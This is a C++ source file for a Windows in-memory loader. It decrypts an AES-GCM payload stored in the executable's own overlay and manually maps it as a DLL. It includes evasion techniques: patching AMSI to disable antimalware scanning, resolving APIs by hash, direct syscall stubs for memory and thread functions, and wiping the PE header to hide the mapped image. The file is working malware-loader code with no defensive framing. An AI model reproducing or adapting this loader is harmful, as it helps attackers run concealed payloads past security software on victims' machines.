#include "common.h"

/* layout after overlay: [32 key][12 nonce][16 tag][4 len][ciphertext] */
static pNtAlloc  nAlloc;  static pNtProt nProt; static pNtWrite nWrite; static pNtThread nThread;

static bool readSelf(std::vector<uint8_t>& out) {
    wchar_t p[MAX_PATH]; GetModuleFileNameW(0, p, MAX_PATH);
    HANDLE f = CreateFileW(p, GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
    if (f == INVALID_HANDLE_VALUE) return false;
    DWORD s = GetFileSize(f, 0); out.resize(s); DWORD r; ReadFile(f, out.data(), s, &r, 0);
    CloseHandle(f); return r == s;
}

/* offset of overlay = end of last section */
static size_t overlayOff(const std::vector<uint8_t>& f) {
    auto* b = (uint8_t*)f.data();
    auto* nt = (IMAGE_NT_HEADERS*)(b + ((IMAGE_DOS_HEADER*)b)->e_lfanew);
    auto* s = IMAGE_FIRST_SECTION(nt); size_t end = 0;
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++)
        if ((size_t)s[i].PointerToRawData + s[i].SizeOfRawData > end)
            end = (size_t)s[i].PointerToRawData + s[i].SizeOfRawData;
    return end;
}

static bool gcmDec(const std::vector<uint8_t>& key, const uint8_t* n,
                   const uint8_t* ct, uint32_t cl, const uint8_t* tag, std::vector<uint8_t>& out) {
    BCRYPT_ALG_HANDLE a; BCRYPT_KEY_HANDLE k;
    if (BCryptOpenAlgorithmProvider(&a, BCRYPT_AES_ALGORITHM, 0, 0) < 0) return false;
    BCryptSetProperty(a, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                      sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
    BCryptGenerateSymmetricKey(a, &k, 0, 0, (PUCHAR)key.data(), (ULONG)key.size(), 0);
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai; BCRYPT_INIT_AUTH_MODE_INFO(ai);
    ai.pbNonce = (PUCHAR)n; ai.cbNonce = 12; ai.pbTag = (PUCHAR)tag; ai.cbTag = 16;
    out.resize(cl); ULONG o = 0;
    NTSTATUS s = BCryptDecrypt(k, (PUCHAR)ct, cl, &ai, 0, 0, out.data(), cl, &o, 0);
    BCryptDestroyKey(k); BCryptCloseAlgorithmProvider(a, 0);
    return s >= 0;
}

/* ---- manual map ---- */
static void* mapDll(std::vector<uint8_t>& pe) {
    auto* b = pe.data();
    auto* dos = (IMAGE_DOS_HEADER*)b;
    auto* nt = (IMAGE_NT_HEADERS*)(b + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;

    size_t img = nt->OptionalHeader.SizeOfImage;
    void* base = 0; SIZE_T sz = img;
    if (nAlloc((HANDLE)-1, &base, 0, &sz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE) < 0) return 0;
    memcpy(base, b, nt->OptionalHeader.SizeOfHeaders);

    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++)
        if (sec[i].SizeOfRawData)
            memcpy((uint8_t*)base + sec[i].VirtualAddress, b + sec[i].PointerToRawData,
                   sec[i].SizeOfRawData);

    /* relocations */
    auto& rel = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (rel.Size) {
        auto* blk = (IMAGE_BASE_RELOCATION*)((uint8_t*)base + rel.VirtualAddress);
        size_t done = 0;
        while (done < rel.Size) {
            int cnt = (blk->SizeOfBlock - 8) / 2;
            auto* e = (uint16_t*)(blk + 1);
            for (int i = 0; i < cnt; i++) {
                if ((e[i] >> 12) == IMAGE_REL_BASED_DIR64) {
                    auto* p = (uint64_t*)((uint8_t*)base + blk->VirtualAddress + (e[i] & 0xFFF));
                    *p += (uint64_t)base - nt->OptionalHeader.ImageBase;
                }
            }
            done += blk->SizeOfBlock;
            blk = (IMAGE_BASE_RELOCATION*)((uint8_t*)blk + blk->SizeOfBlock);
        }
    }

    /* imports */
    auto& imp = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (imp.Size) {
        auto* d = (IMAGE_IMPORT_DESCRIPTOR*)((uint8_t*)base + imp.VirtualAddress);
        for (; d->Name; d++) {
            HMODULE m = LoadLibraryA((char*)base + d->Name);
            auto* th = (IMAGE_THUNK_DATA*)((uint8_t*)base + d->FirstThunk);
            auto* of = (IMAGE_THUNK_DATA*)((uint8_t*)base + d->OriginalFirstThunk);
            for (; of->u1.AddressOfData; of++, th++) {
                void* fn;
                if (of->u1.Ordinal & IMAGE_ORDINAL_FLAG)
                    fn = GetProcAddress(m, (char*)(of->u1.Ordinal & 0xFFFF));
                else {
                    auto* in = (IMAGE_IMPORT_BY_NAME*)((uint8_t*)base + of->u1.AddressOfData);
                    fn = GetProcAddress(m, in->Name);
                }
                th->u1.Function = (uint64_t)fn;
            }
        }
    }

    /* protections */
    DWORD old;
    nProt((HANDLE)-1, &base, &sz, PAGE_READONLY, &old);
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        void* p = (uint8_t*)base + sec[i].VirtualAddress;
        SIZE_T s = sec[i].Misc.VirtualSize;
        DWORD prot = PAGE_READONLY;
        if (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)
            prot = (sec[i].Characteristics & IMAGE_SCN_MEM_WRITE) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
        else if (sec[i].Characteristics & IMAGE_SCN_MEM_WRITE) prot = PAGE_READWRITE;
        nProt((HANDLE)-1, &p, &s, prot, &old);
    }
    /* header stomp */
    DWORD o2; void* h = base; SIZE_T hs = nt->OptionalHeader.SizeOfHeaders;
    nProt((HANDLE)-1, &h, &hs, PAGE_READWRITE, &o2);
    memset(base, 0, 0x40);
    nProt((HANDLE)-1, &h, &hs, PAGE_READONLY, &o2);
    return base;
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    patchAmsi();

    HMODULE ntdll = modByHash(H("ntdll.dll"));
    nAlloc  = (pNtAlloc) sc::stub(sc::ssn("NtAllocateVirtualMemory"));
    nProt   = (pNtProt)  sc::stub(sc::ssn("NtProtectVirtualMemory"));
    nWrite  = (pNtWrite) sc::stub(sc::ssn("NtWriteVirtualMemory"));
    nThread = (pNtThread)sc::stub(sc::ssn("NtCreateThreadEx"));

    std::vector<uint8_t> self;
    if (!readSelf(self)) return 1;
    size_t off = overlayOff(self);
    if (self.size() < off + 68) return 2;

    std::vector<uint8_t> key(self.begin() + off, self.begin() + off + 32);
    const uint8_t* nonce = self.data() + off + 32;
    const uint8_t* tag   = self.data() + off + 48;
    uint32_t len = *(uint32_t*)(self.data() + off + 64);
    if (off + 68 + len > self.size()) return 3;

    std::vector<uint8_t> pe;
    if (!gcmDec(key, nonce, self.data() + off + 68, len, tag, pe)) return 4;

    void* base = mapDll(pe);
    if (!base) return 5;

    auto* nt = (IMAGE_NT_HEADERS*)((uint8_t*)base +
               ((IMAGE_DOS_HEADER*)base)->e_lfanew);
    auto entry = (DWORD(WINAPI*)(void*))((uint8_t*)base + nt->OptionalHeader.AddressOfEntryPoint);

    /* call entry as DLL_PROCESS_ATTACH; thread it so we return fast */
    void* args[1] = { base };
    HANDLE th;
    nThread(&th, 0x1FFFFF, 0, (HANDLE)-1, entry, args, 0, 0, 0, 0);
    if (th) WaitForSingleObject(th, 20000);
    return 0;
}